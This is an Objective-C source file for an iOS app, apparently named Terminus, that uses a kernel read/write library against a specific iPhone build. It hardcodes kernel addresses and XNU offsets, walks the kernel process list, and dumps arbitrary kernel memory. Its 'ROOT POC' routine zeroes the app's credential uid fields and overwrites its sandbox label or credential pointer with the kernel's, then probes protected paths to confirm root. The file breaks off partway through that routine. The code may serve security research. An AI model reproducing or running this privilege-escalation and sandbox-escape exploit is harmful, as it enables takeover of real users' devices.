#import "krw.h"

#import <UIKit/UIKit.h>
#import <sys/sysctl.h>
#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <string.h>
#import <unistd.h>

// Static addresses for the iPhone15,2 / 24B119 kernel (taken from the
// matching kernel-format IPA); add the KASLR slide for runtime addresses.
static const uint64_t kStaticKernelBase   = 0xfffffff00700c000ULL;
static const uint64_t kStaticKernprocSlot = 0xfffffff007c6f380ULL;
static const uint64_t kStaticGetpidAddr   = 0xfffffff00a70d6ccULL;
static const uint64_t kStaticGetuidAddr   = 0xfffffff00a70d7d0ULL;

// XNU layout offsets (24B119; cross-checked against getpid/getppid/getuid
// disassembly and the matching xnu task/proc/cred headers).
static const uint64_t kProcListPrev  = 0x8;
static const uint64_t kProcPpid      = 0x20;
static const uint64_t kProcProcRo    = 0x18;
static const uint64_t kProcPid       = 0x60;
static const uint64_t kProcRoProPr   = 0x0;
static const uint64_t kProcRoTask    = 0x8;
static const uint64_t kProcRoIdVers  = 0x18;
static const uint64_t kProcRoCsFlags = 0x24;
static const uint64_t kProcRoUCred   = 0x28;
static const uint64_t kCredRef       = 0x10;
static const uint64_t kCredUid       = 0x18;
static const uint64_t kCredRuid      = 0x1c;
static const uint64_t kCredSvuid     = 0x20;
static const uint64_t kCredLabel     = 0x78;

static BOOL IsKernelPointer(uint64_t value)
{
    return value >= 0xffff000000000000ULL;
}

static BOOL KReadAt(uint64_t address, void *output, size_t size)
{
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static BOOL KRead64(uint64_t address, uint64_t *value)
{
    return KReadAt(address, value, sizeof(*value));
}

static BOOL KRead32(uint64_t address, uint32_t *value)
{
    return KReadAt(address, value, sizeof(*value));
}

static BOOL ParseHexAddress(NSString *text, uint64_t *value)
{
    NSString *s = [[text stringByTrimmingCharactersInSet:
        [NSCharacterSet whitespaceAndNewlineCharacterSet]] lowercaseString];
    if ([s hasPrefix:@"0x"]) s = [s substringFromIndex:2];
    if (s.length == 0 || s.length > 16) return NO;
    uint64_t result = 0;
    for (NSUInteger i = 0; i < s.length; i++) {
        unichar c = [s characterAtIndex:i];
        uint64_t digit;
        if (c >= '0' && c <= '9') digit = c - '0';
        else if (c >= 'a' && c <= 'f') digit = 10 + (c - 'a');
        else return NO;
        result = (result << 4) | digit;
    }
    *value = result;
    return YES;
}

static NSString *ProbeOpen(NSString *path)
{
    int fd = open(path.UTF8String, O_RDONLY);
    if (fd < 0) {
        return [NSString stringWithFormat:@"open(%@): denied errno=%d (%s)",
                path, errno, strerror(errno)];
    }
    close(fd);
    return [NSString stringWithFormat:@"open(%@): OK", path];
}

static NSString *ProbeDir(NSString *path)
{
    DIR *dir = opendir(path.UTF8String);
    if (!dir) {
        return [NSString stringWithFormat:@"opendir(%@): denied errno=%d (%s)",
                path, errno, strerror(errno)];
    }
    NSMutableArray<NSString *> *names = [NSMutableArray array];
    struct dirent *entry;
    while ((entry = readdir(dir)) && names.count < 4) {
        if (strcmp(entry->d_name, ".") == 0 ||
            strcmp(entry->d_name, "..") == 0) continue;
        NSString *name = [NSString stringWithUTF8String:entry->d_name];
        if (name) [names addObject:name];
    }
    closedir(dir);
    return [NSString stringWithFormat:@"opendir(%@): OK (%lu visible: %@)",
            path, (unsigned long)names.count,
            [names componentsJoinedByString:@", "]];
}

static NSString *ProbeWrite(NSString *path)
{
    int fd = open(path.UTF8String, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) {
        return [NSString stringWithFormat:@"write(%@): denied errno=%d (%s)",
                path, errno, strerror(errno)];
    }
    const char *payload = "Terminus data-only root/sandbox proof\n";
    ssize_t n = write(fd, payload, strlen(payload));
    close(fd);
    if (n <= 0) {
        return [NSString stringWithFormat:@"write(%@): write failed errno=%d",
                path, errno];
    }
    return [NSString stringWithFormat:@"write(%@): OK (%zd bytes)", path, n];
}

static NSString *SystemValue(const char *name)
{
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size < 2) {
        return @"?";
    }

    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) {
        return @"?";
    }
    return [NSString stringWithUTF8String:data.bytes] ?: @"?";
}

@interface TerminusViewController : UIViewController
@property(nonatomic) UITextView *output;
@property(nonatomic) UITextField *peekField;
@property(nonatomic) UIButton *peekButton;
@property(nonatomic) UIButton *pocButton;
@property(nonatomic) UIButton *runButton;
@property(nonatomic) NSMutableArray<NSString *> *pendingLogs;
@property(nonatomic) BOOL logFlushPending;
@property(nonatomic) BOOL running;
@property(nonatomic) BOOL autoStarted;
@property(nonatomic, copy) NSString *logPath;
@end

@implementation TerminusViewController

- (NSString *)headerText
{
    return [NSString stringWithFormat:
        @"Terminus\n%@ / %@\n\nTap RUN TESTS to initialize and verify kernel I/O.\n",
        SystemValue("hw.machine"), SystemValue("kern.osversion")];
}

- (void)viewDidLoad
{
    [super viewDidLoad];
    self.view.backgroundColor = UIColor.blackColor;

    self.output = [UITextView new];
    self.output.translatesAutoresizingMaskIntoConstraints = NO;
    self.output.backgroundColor = UIColor.blackColor;
    self.output.textColor = UIColor.whiteColor;
    self.output.font = [UIFont monospacedSystemFontOfSize:12
                                                   weight:UIFontWeightRegular];
    self.output.editable = NO;
    self.output.alwaysBounceVertical = YES;
    self.output.text = self.headerText;
    self.pendingLogs = [NSMutableArray array];

    // Files-app log export: UIFileSharingEnabled exposes Documents, so the
    // per-run log below can be copied out from Files > On My iPhone >
    // Terminus without a computer.
    NSURL *documents = [[[NSFileManager defaultManager]
        URLsForDirectory:NSDocumentDirectory
               inDomains:NSUserDomainMask] firstObject];
    if (documents) {
        NSString *name = [NSString stringWithFormat:@"terminus-%@-%@.log",
                          SystemValue("hw.machine"),
                          SystemValue("kern.osversion")];
        self.logPath = [[documents URLByAppendingPathComponent:name] path];
    }

    self.peekField = [UITextField new];
    self.peekField.translatesAutoresizingMaskIntoConstraints = NO;
    self.peekField.backgroundColor = [UIColor colorWithWhite:0.12 alpha:1.0];
    self.peekField.textColor = UIColor.whiteColor;
    self.peekField.font = [UIFont monospacedSystemFontOfSize:12
                                                      weight:UIFontWeightRegular];
    self.peekField.placeholder = @"optional kernel address to dump (hex)";
    self.peekField.autocapitalizationType = UITextAutocapitalizationTypeNone;
    self.peekField.autocorrectionType = UITextAutocorrectionTypeNo;
    self.peekField.keyboardType = UIKeyboardTypeASCIICapable;
    self.peekField.returnKeyType = UIReturnKeyDone;
    self.peekField.layer.borderWidth = 1.0;
    self.peekField.layer.borderColor = [UIColor colorWithWhite:0.3 alpha:1.0].CGColor;
    self.peekField.layer.cornerRadius = 4.0;
    self.peekField.leftView = [[UIView alloc] initWithFrame:CGRectMake(0, 0, 8, 8)];
    self.peekField.leftViewMode = UITextFieldViewModeAlways;
    self.peekField.rightView = [[UIView alloc] initWithFrame:CGRectMake(0, 0, 8, 8)];
    self.peekField.rightViewMode = UITextFieldViewModeAlways;

    self.peekButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.peekButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.peekButton.backgroundColor = [UIColor colorWithRed:0.15 green:0.35 blue:0.55 alpha:1.0];
    self.peekButton.tintColor = UIColor.whiteColor;
    self.peekButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                                weight:UIFontWeightSemibold];
    [self.peekButton setTitle:@"KERNEL PEEK (READ-ONLY)" forState:UIControlStateNormal];
    [self.peekButton addTarget:self action:@selector(runPeek)
              forControlEvents:UIControlEventTouchUpInside];

    self.pocButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.pocButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.pocButton.backgroundColor = [UIColor colorWithRed:0.45 green:0.25 blue:0.12 alpha:1.0];
    self.pocButton.tintColor = UIColor.whiteColor;
    self.pocButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                               weight:UIFontWeightSemibold];
    [self.pocButton setTitle:@"ROOT POC (CRED/SANDBOX)" forState:UIControlStateNormal];
    [self.pocButton addTarget:self action:@selector(runPoc)
             forControlEvents:UIControlEventTouchUpInside];

    self.runButton = [UIButton buttonWithType:UIButtonTypeSystem];
    self.runButton.translatesAutoresizingMaskIntoConstraints = NO;
    self.runButton.backgroundColor = UIColor.whiteColor;
    self.runButton.tintColor = UIColor.blackColor;
    self.runButton.titleLabel.font = [UIFont monospacedSystemFontOfSize:14
                                                               weight:UIFontWeightSemibold];
    [self.runButton setTitle:@"RUN TESTS" forState:UIControlStateNormal];
    [self.runButton addTarget:self action:@selector(run)
             forControlEvents:UIControlEventTouchUpInside];

    [self.view addSubview:self.output];
    [self.view addSubview:self.peekField];
    [self.view addSubview:self.peekButton];
    [self.view addSubview:self.pocButton];
    [self.view addSubview:self.runButton];
    UILayoutGuide *safe = self.view.safeAreaLayoutGuide;
    [NSLayoutConstraint activateConstraints:@[
        [self.output.topAnchor constraintEqualToAnchor:safe.topAnchor],
        [self.output.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor
                                                  constant:12],
        [self.output.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor
                                                   constant:-12],
        [self.output.bottomAnchor constraintEqualToAnchor:self.peekField.topAnchor
                                                 constant:-8],
        [self.peekField.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.peekField.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.peekField.heightAnchor constraintEqualToConstant:34],
        [self.peekField.bottomAnchor constraintEqualToAnchor:self.peekButton.topAnchor
                                                   constant:-8],
        [self.peekButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.peekButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.peekButton.heightAnchor constraintEqualToConstant:44],
        [self.peekButton.bottomAnchor constraintEqualToAnchor:self.pocButton.topAnchor
                                                    constant:-8],
        [self.pocButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.pocButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.pocButton.heightAnchor constraintEqualToConstant:44],
        [self.pocButton.bottomAnchor constraintEqualToAnchor:self.runButton.topAnchor
                                                   constant:-8],
        [self.runButton.leadingAnchor constraintEqualToAnchor:self.output.leadingAnchor],
        [self.runButton.trailingAnchor constraintEqualToAnchor:self.output.trailingAnchor],
        [self.runButton.bottomAnchor constraintEqualToAnchor:safe.bottomAnchor
                                                    constant:-10],
        [self.runButton.heightAnchor constraintEqualToConstant:44],
    ]];
}

- (void)viewDidAppear:(BOOL)animated
{
    [super viewDidAppear:animated];
    if (self.autoStarted ||
        ![NSProcessInfo.processInfo.arguments containsObject:@"--auto"]) {
        return;
    }
    self.autoStarted = YES;
    [self run];
}

- (void)resetLogFile
{
    if (!self.logPath) return;
    NSDateFormatter *formatter = [NSDateFormatter new];
    formatter.dateFormat = @"yyyy-MM-dd HH:mm:ss ZZZ";
    NSString *head = [NSString stringWithFormat:@"%@started: %@\n",
                      self.headerText,
                      [formatter stringFromDate:[NSDate date]]];
    [head writeToFile:self.logPath
           atomically:YES
             encoding:NSUTF8StringEncoding
                error:nil];
}

- (void)appendLogFile:(NSString *)line
{
    if (!self.logPath || !line.length) return;
    NSFileHandle *handle =
        [NSFileHandle fileHandleForWritingAtPath:self.logPath];
    if (handle == nil) {
        [[NSFileManager defaultManager] createFileAtPath:self.logPath
                                                contents:nil
                                              attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:self.logPath];
    }
    if (handle == nil) return;
    @try {
        [handle seekToEndOfFile];
        [handle writeData:[[line stringByAppendingString:@"\n"]
                              dataUsingEncoding:NSUTF8StringEncoding]];
    } @catch (id exception) {
    } @finally {
        [handle closeFile];
    }
}

- (void)appendNow:(NSString *)line
{
    self.output.text = [self.output.text stringByAppendingFormat:@"%@\n", line];
    [self.output scrollRangeToVisible:NSMakeRange(self.output.text.length, 0)];
    [self appendLogFile:line];
}

- (void)flushLogs
{
    if (!self.pendingLogs.count) return;
    [self appendNow:[self.pendingLogs componentsJoinedByString:@"\n"]];
    [self.pendingLogs removeAllObjects];
}

- (void)append:(NSString *)line
{
    if (!line.length) return;
    dispatch_async(dispatch_get_main_queue(), ^{
        [self flushLogs];
        [self appendNow:line];
    });
}

- (void)appendLog:(NSString *)line
{
    if (!line.length) return;
    dispatch_async(dispatch_get_main_queue(), ^{
        [self.pendingLogs addObject:line];
        if (self.logFlushPending) return;
        self.logFlushPending = YES;
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 250 * NSEC_PER_MSEC),
                       dispatch_get_main_queue(), ^{
            self.logFlushPending = NO;
            [self flushLogs];
        });
    });
}

- (void)appendStage:(NSString *)title
{
    [self append:[NSString stringWithFormat:@"\n== %@ ==", title]];
}

- (void)setRunTitle:(NSString *)title
{
    dispatch_async(dispatch_get_main_queue(), ^{
        [self.runButton setTitle:title forState:UIControlStateNormal];
    });
}

- (void)finish:(int)status
{
    dispatch_async(dispatch_get_main_queue(), ^{
        [self appendNow:[NSString stringWithFormat:
            @"\n== RESULT: %@ (status %d) ==",
            status == KRWStatusOK ? @"PASS" : @"FAIL", status]];
        self.running = NO;
        self.runButton.enabled = status != KRWStatusOK;
        self.peekButton.enabled = YES;
        self.pocButton.enabled = YES;
        [self.runButton setTitle:status == KRWStatusOK ? @"PASS" : @"TRY AGAIN"
                         forState:UIControlStateNormal];
    });
}

- (void)setAllButtonsEnabled:(BOOL)enabled
{
    dispatch_async(dispatch_get_main_queue(), ^{
        self.runButton.enabled = enabled;
        self.peekButton.enabled = enabled;
        self.pocButton.enabled = enabled;
    });
}

- (void)writeReportFile:(NSArray<NSString *> *)lines name:(NSString *)name
{
    NSURL *documents = [[[NSFileManager defaultManager]
        URLsForDirectory:NSDocumentDirectory
               inDomains:NSUserDomainMask] firstObject];
    if (!documents) return;
    NSString *path = [[documents URLByAppendingPathComponent:name] path];
    [[lines componentsJoinedByString:@"\n"] writeToFile:path atomically:YES
        encoding:NSUTF8StringEncoding error:nil];
}

- (int)ensureReadyWithLogger:(krw_log_block_t)logger
{
    if (krw_is_ready()) return KRWStatusOK;
    int status = krw_init(logger);
    if (status == KRWStatusSlideStaged) status = krw_init(logger);
    return status;
}

- (void)finishExternal:(NSString *)label status:(int)status
{
    dispatch_async(dispatch_get_main_queue(), ^{
        [self flushLogs];
        [self appendNow:[NSString stringWithFormat:
            @"\n== %@ RESULT: %@ (status %d) ==", label,
            status == KRWStatusOK ? @"PASS" : @"FAIL", status]];
        self.running = NO;
        self.runButton.enabled = YES;
        self.peekButton.enabled = YES;
        self.pocButton.enabled = YES;
        [self.runButton setTitle:@"RUN TESTS" forState:UIControlStateNormal];
    });
}

- (void)runPeek
{
    if (self.running) return;
    self.running = YES;
    [self setAllButtonsEnabled:NO];
    NSString *addressText = self.peekField.text ?: @"";
    self.output.text = self.headerText;
    [self resetLogFile];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableArray<NSString *> *report = [NSMutableArray array];
        void (^emit)(NSString *) = ^(NSString *line) {
            [report addObject:line];
            [self append:line];
        };
        krw_log_block_t logger = ^(NSString *line) { [self appendLog:line]; };
        emit(@"== KERNEL PEEK ==");
        int status = [self ensureReadyWithLogger:logger];
        if (status != KRWStatusOK) {
            emit([NSString stringWithFormat:@"init failed: %@",
                  krw_last_error() ?: @"unknown"]);
            [self writeReportFile:report name:@"kernel-peek.txt"];
            [self finishExternal:@"KERNEL PEEK" status:status];
            return;
        }
        KRWInfo info = krw_info();
        uint64_t slide = info.kernelSlide;
        emit([NSString stringWithFormat:@"kernel base=%#llx slide=%#llx",
              info.kernelBase, slide]);

        BOOL bulk = (krw_kread_bulk_session_begin() == KRWStatusOK);
        emit(bulk ? @"read mode: acknowledged bulk cache"
                  : @"read mode: sealed single reads (slow)");

        // 1) live Mach-O header at the kernel base
        uint8_t hdr[32] = {0};
        if (KReadAt(info.kernelBase, hdr, sizeof(hdr))) {
            uint32_t magic = 0, cputype = 0, cpusubtype = 0, filetype = 0;
            uint32_t ncmds = 0, sizeofcmds = 0, flags = 0;
            memcpy(&magic, hdr + 0, 4);
            memcpy(&cputype, hdr + 4, 4);
            memcpy(&cpusubtype, hdr + 8, 4);
            memcpy(&filetype, hdr + 12, 4);
            memcpy(&ncmds, hdr + 16, 4);
            memcpy(&sizeofcmds, hdr + 20, 4);
            memcpy(&flags, hdr + 24, 4);
            emit([NSString stringWithFormat:
                @"mach_header magic=%#x cputype=%#x cpusubtype=%#x filetype=%u ncmds=%u sizeofcmds=%u flags=%#x",
                magic, cputype, cpusubtype, filetype, ncmds, sizeofcmds, flags]);
        } else {
            emit(@"mach_header read FAILED");
        }

        // 2) fixed segment layout derived from the 24B119 kernelcache
        struct { const char *name; uint64_t va; uint64_t size; const char *prot; } segs[] = {
            {"__TEXT",        0xfffffff00700c000ULL, 0xfc000,  "r-x"},
            {"__TEXT_EXEC",   0xfffffff00a1a8000ULL, 0x89c000, "r-x"},
            {"__DATA_CONST",  0xfffffff007bbc000ULL, 0xd4000,  "r--"},
            {"__DATA_SPTM",   0xfffffff00ac90000ULL, 0x4c000,  "r--"},
            {"__DATA",        0xfffffff00ace4000ULL, 0xd4000,  "rw-"},
            {"__BOOTDATA",    0xfffffff00adb8000ULL, 0x44000,  "rw-"},
            {"__LINKEDIT",    0xfffffff00af3c000ULL, 0x65f51,  "r--"},
        };
        emit(@"segments (layout from bundled kernelcache):");
        for (size_t i = 0; i < sizeof(segs) / sizeof(segs[0]); i++) {
            uint64_t rva = segs[i].va - kStaticKernelBase + info.kernelBase;
            emit([NSString stringWithFormat:@"  %-13s %#llx-%#llx %s",
                  segs[i].name, rva, rva + segs[i].size - 1, segs[i].prot]);
        }

        // 3) kernproc and the allproc process list
        uint64_t kernSlot = kStaticKernprocSlot + slide;
        uint64_t kernproc = 0;
        uint32_t mypid = (uint32_t)getpid();
        if (KRead64(kernSlot, &kernproc) && IsKernelPointer(kernproc)) {
            uint32_t kpid = 0;
            BOOL haveKpid = KRead32(kernproc + kProcPid, &kpid);
            emit([NSString stringWithFormat:
                @"kernproc slot @%#llx -> %#llx (pid=%u)",
                kernSlot, kernproc, haveKpid ? kpid : 0xffffffffu]);
            int maxProcs = bulk ? 24 : 6;
            uint64_t cur = kernproc;
            int count = 0;
            BOOL foundSelf = NO;
            for (int i = 0; i < maxProcs; i++) {
                uint64_t prev = 0;
                if (!KRead64(cur + kProcListPrev, &prev) ||
                    !IsKernelPointer(prev) || prev == cur) break;
                // allproc head lives in the static kernel image
                if (prev >= info.kernelBase &&
                    prev < info.kernelBase + 0x4200000ULL) break;
                uint64_t leNext = 0;
                if (!KRead64(prev, &leNext) || leNext != cur) break;
                uint32_t pid = 0;
                if (!KRead32(prev + kProcPid, &pid)) break;
                if (pid == 0 || pid > 200000) break;
                if (pid == mypid) foundSelf = YES;
                emit([NSString stringWithFormat:
                    @"allproc[%d] proc=%#llx pid=%u%@",
                    count, prev, pid, pid == mypid ? @"  <-- this app" : @""]);
                count++;
                cur = prev;
            }
            emit([NSString stringWithFormat:
                @"walked %d processes; own pid %u %@", count, mypid,
                foundSelf ? @"found" : @"not in window"]);
        } else {
            emit([NSString stringWithFormat:
                @"kernproc slot read FAILED @%#llx", kernSlot]);
        }

        // 4) live code checks at known entry points
        uint64_t checks[2] = { kStaticGetpidAddr + slide,
                               kStaticGetuidAddr + slide };
        const char *names[2] = { "getpid", "getuid" };
        for (int i = 0; i < 2; i++) {
            uint64_t w0 = 0, w1 = 0;
            if (KRead64(checks[i], &w0) && KRead64(checks[i] + 8, &w1)) {
                emit([NSString stringWithFormat:
                    @"%s @%#llx live=%016llx %016llx", names[i],
                    checks[i], w0, w1]);
            } else {
                emit([NSString stringWithFormat:@"%s @%#llx read FAILED",
                      names[i], checks[i]]);
            }
        }

        // 5) optional arbitrary address dump
        uint64_t ask = 0;
        if (ParseHexAddress(addressText, &ask)) {
            uint8_t bytes[64] = {0};
            if (KReadAt(ask, bytes, sizeof(bytes))) {
                emit([NSString stringWithFormat:@"dump @%#llx:", ask]);
                for (int off = 0; off < 64; off += 16) {
                    NSMutableString *hex = [NSMutableString string];
                    for (int j = 0; j < 16; j++) {
                        [hex appendFormat:@"%02x ", bytes[off + j]];
                    }
                    emit([NSString stringWithFormat:@"%#llx: %@",
                          ask + (uint64_t)off, hex]);
                }
            } else {
                emit([NSString stringWithFormat:@"dump @%#llx read FAILED", ask]);
            }
        } else if (addressText.length) {
            emit([NSString stringWithFormat:@"address field not hex: %@",
                  addressText]);
        }

        if (bulk) {
            int closeStatus = krw_kread_bulk_session_end();
            emit(closeStatus == KRWStatusOK ? @"bulk read session: closed"
                                            : @"bulk read session: close FAILED");
        }
        [self writeReportFile:report name:@"kernel-peek.txt"];
        [self finishExternal:@"KERNEL PEEK" status:KRWStatusOK];
    });
}

- (void)runPoc
{
    if (self.running) return;
    self.running = YES;
    [self setAllButtonsEnabled:NO];
    self.output.text = self.headerText;
    [self resetLogFile];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableArray<NSString *> *report = [NSMutableArray array];
        void (^emit)(NSString *) = ^(NSString *line) {
            [report addObject:line];
            [self append:line];
        };
        void (^done)(int) = ^(int status) {
            [self writeReportFile:report name:@"root-poc.txt"];
            [self finishExternal:@"ROOT POC" status:status];
        };
        krw_log_block_t logger = ^(NSString *line) { [self appendLog:line]; };
        emit(@"== ROOT / SANDBOX POC ==");
        int status = [self ensureReadyWithLogger:logger];
        if (status != KRWStatusOK) {
            emit([NSString stringWithFormat:@"init failed: %@",
                  krw_last_error() ?: @"unknown"]);
            done(status);
            return;
        }
        KRWInfo info = krw_info();
        uint64_t slide = info.kernelSlide;
        uint32_t mypid = (uint32_t)getpid();
        uid_t myuid = getuid();
        uid_t myeuid = geteuid();
        emit([NSString stringWithFormat:
            @"pid=%u uid=%u euid=%u slide=%#llx base=%#llx",
            mypid, myuid, myeuid, slide, info.kernelBase]);

        emit(@"-- before (sandboxed) --");
        emit(ProbeOpen(@"/private/var/root"));
        emit(ProbeDir(@"/private/var/mobile/Containers/Data/Application"));
        emit(ProbeOpen(@"/private/var/mobile/Library/Preferences/.GlobalPreferences.plist"));

        BOOL bulk = (krw_kread_bulk_session_begin() == KRWStatusOK);
        emit(bulk ? @"read mode: acknowledged bulk cache"
                  : @"read mode: sealed single reads (slow)");

        uint64_t kernSlot = kStaticKernprocSlot + slide;
        uint64_t kernproc = 0;
        if (!KRead64(kernSlot, &kernproc) || !IsKernelPointer(kernproc)) {
            emit(@"FAIL: cannot read kernproc pointer");
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusPrimitiveFailed);
            return;
        }
        uint32_t kpid = 0xffffffffu;
        if (!KRead32(kernproc + kProcPid, &kpid) || kpid != 0) {
            emit([NSString stringWithFormat:
                @"FAIL: kernproc pid validation failed (pid=%u)", kpid]);
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        emit([NSString stringWithFormat:@"kernproc=%#llx (pid=0 verified)",
              kernproc]);

        uint64_t myproc = 0;
        uint64_t cur = kernproc;
        int maxProcs = bulk ? 96 : 12;
        for (int i = 0; i < maxProcs; i++) {
            uint64_t prev = 0;
            if (!KRead64(cur + kProcListPrev, &prev) ||
                !IsKernelPointer(prev) || prev == cur) break;
            if (prev >= info.kernelBase &&
                prev < info.kernelBase + 0x4200000ULL) break;
            uint64_t leNext = 0;
            if (!KRead64(prev, &leNext) || leNext != cur) break;
            uint32_t pid = 0;
            if (!KRead32(prev + kProcPid, &pid) || pid == 0 || pid > 200000) break;
            if (pid == mypid) { myproc = prev; break; }
            cur = prev;
        }
        if (!myproc) {
            emit(@"FAIL: own proc not found in allproc walk");
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        emit([NSString stringWithFormat:@"own proc=%#llx (pid=%u verified)",
              myproc, mypid]);

        uint64_t procro = 0, backref = 0, task = 0, mycred = 0;
        uint32_t csflags = 0;
        if (!KRead64(myproc + kProcProcRo, &procro) ||
            !IsKernelPointer(procro)) {
            emit(@"FAIL: p_proc_ro pointer invalid");
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        if (!KRead64(procro + kProcRoProPr, &backref) || backref != myproc) {
            emit([NSString stringWithFormat:
                @"FAIL: proc_ro backref mismatch (got %#llx)", backref]);
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        KRead64(procro + kProcRoTask, &task);
        KRead32(procro + kProcRoCsFlags, &csflags);
        if (!KRead64(procro + kProcRoUCred, &mycred) ||
            !IsKernelPointer(mycred)) {
            emit(@"FAIL: p_ucred pointer invalid");
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        uint64_t uidq = 0;
        if (!KRead64(mycred + kCredUid, &uidq)) {
            emit(@"FAIL: cannot read cred uid fields");
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        uint32_t credEuid = (uint32_t)(uidq & 0xffffffffULL);
        uint32_t credRuid = (uint32_t)(uidq >> 32);
        if (credEuid != (uint32_t)myeuid || credRuid != (uint32_t)myuid) {
            emit([NSString stringWithFormat:
                @"FAIL: cred layout mismatch (cred uid=%u ruid=%u, process euid=%u uid=%u); no writes",
                credEuid, credRuid, (unsigned)myeuid, (unsigned)myuid]);
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        uint32_t svuid = 0;
        KRead32(mycred + kCredSvuid, &svuid);
        uint64_t cref = 0;
        KRead64(mycred + kCredRef, &cref);
        if (svuid != (uint32_t)myuid || cref == 0 || cref > 100000) {
            emit([NSString stringWithFormat:
                @"FAIL: cred layout sanity failed (svuid=%u ref=%llu); no writes",
                svuid, cref]);
            if (bulk) krw_kread_bulk_session_end();
            done(KRWStatusVerificationFailed);
            return;
        }
        uint64_t mylabel = 0;
        BOOL myLabelOK = KRead64(mycred + kCredLabel, &mylabel) &&
            IsKernelPointer(mylabel) && (mylabel & 7ULL) == 0;
        emit([NSString stringWithFormat:
            @"proc_ro=%#llx task=%#llx csflags=%#x", procro, task, csflags]);
        emit([NSString stringWithFormat:
            @"cred=%#llx cr_ref=%llu euid=%u uid=%u svuid=%u label@+0x78=%#llx (%@)",
            mycred, cref, credEuid, credRuid, svuid, mylabel,
            myLabelOK ? @"pointer" : @"NOT a pointer"]);

        uint64_t kproc_ro = 0, kcred = 0, klabel = 0;
        uint64_t kuidq = 0;
        BOOL kprocOK = KRead64(kernproc + kProcProcRo, &kproc_ro) &&
            IsKernelPointer(kproc_ro);
        uint64_t kback = 0;
        if (kprocOK) {
            kprocOK = KRead64(kproc_ro + kProcRoProPr, &kback) &&
                kback == kernproc;
        }
        BOOL kcredOK = kprocOK &&
            KRead64(kproc_ro + kProcRoUCred, &kcred) &&
            IsKernelPointer(kcred) &&
            KRead64(kcred + kCredUid, &kuidq) &&
            (uint32_t)kuidq == 0 && (uint32_t)(kuidq >> 32) == 0;
        BOOL kLabelOK = kcredOK &&
            KRead64(kcred + kCredLabel, &klabel) &&
            IsKernelPointer(klabel) && (klabel & 7ULL) == 0;
        emit([NSString stringWithFormat:
            @"kernproc proc_ro=%#llx cred=%#llx (uid/ruid 0: %@) label=%#llx (%@)",
            kproc_ro, kcred, kcredOK ? @"yes" : @"no", klabel,
            kLabelOK ? @"pointer" : @"NOT a pointer"]);

        BOOL canLabelMax = myLabelOK && kLabelOK && klabel > mylabel;
        BOOL canCredMax = IsKernelPointer(kcred) && kcred > mycred &&
            kcredOK;
        emit([NSString stringWithFormat:
            @"ordering: label my=%#llx kern=%#llx (max-write %@); cred my=%#llx kern=%#llx (max-write %@)",
            mylabel, klabel, canLabelMax ? @"possible" : @"no",
            mycred, kcred, canCredMax ? @"possible" : @"no"]);

        if (bulk) {
            int closeStatus = krw_kread_bulk_session_end();
            emit(closeStatus == KRWStatusOK ? @"bulk read session: closed"
                                            : @"bulk read session: close FAILED");
        }

        emit(@"-- write stage (slow; several minutes) --");
        BOOL rootOK = NO;
        BOOL sandboxOK = NO;
        uint64_t uidTarget = mycred + kCredUid;
        emit([NSString stringWithFormat:
            @"write 1: kzero64 uid/ruid qword @%#llx", uidTarget]);
        int ws = krw_kzero64(uidTarget);
        if (ws != KRWStatusOK) {
            emit([NSString stringWithFormat:@"kzero64 failed: %@",
                  krw_last_error()]);
        } else {
            uid_t ru = getuid();
            uid_t eu = geteuid();
            emit([NSString stringWithFormat:
                @"after kzero64: getuid()=%u geteuid()=%u",
                (unsigned)ru, (unsigned)eu]);
            rootOK = (ru == 0 && eu == 0);
        }

        if (canLabelMax) {
            uint64_t labelTarget = mycred + kCredLabel;
            emit([NSString stringWithFormat:
                @"write 2: kmax64 cr_label @%#llx <- %#llx",
                labelTarget, klabel]);
            int ls = krw_kmax64(labelTarget, klabel);
            if (ls == KRWStatusOK) {
                uint64_t lv = 0;
                if (KRead64(labelTarget, &lv) && lv == klabel) {
                    sandboxOK = YES;
                    emit([NSString stringWithFormat:
                        @"cr_label readback=%#llx (match)", lv]);
                } else {
                    emit([NSString stringWithFormat:
                        @"cr_label readback=%#llx (MISMATCH)", lv]);
                }
            } else {
                emit([NSString stringWithFormat:@"kmax64 cr_label failed: %@",
                      krw_last_error()]);
            }
        } else if (canCredMax) {
            uint64_t credTarget = procro + kProcRoUCred;
            emit([NSString stringWithFormat:
                @"write 2: kmax64 proc_ro->p_ucred @%#llx <- %#llx",
                credTarget, kcred]);
            int ls = krw_kmax64(credTarget, kcred);
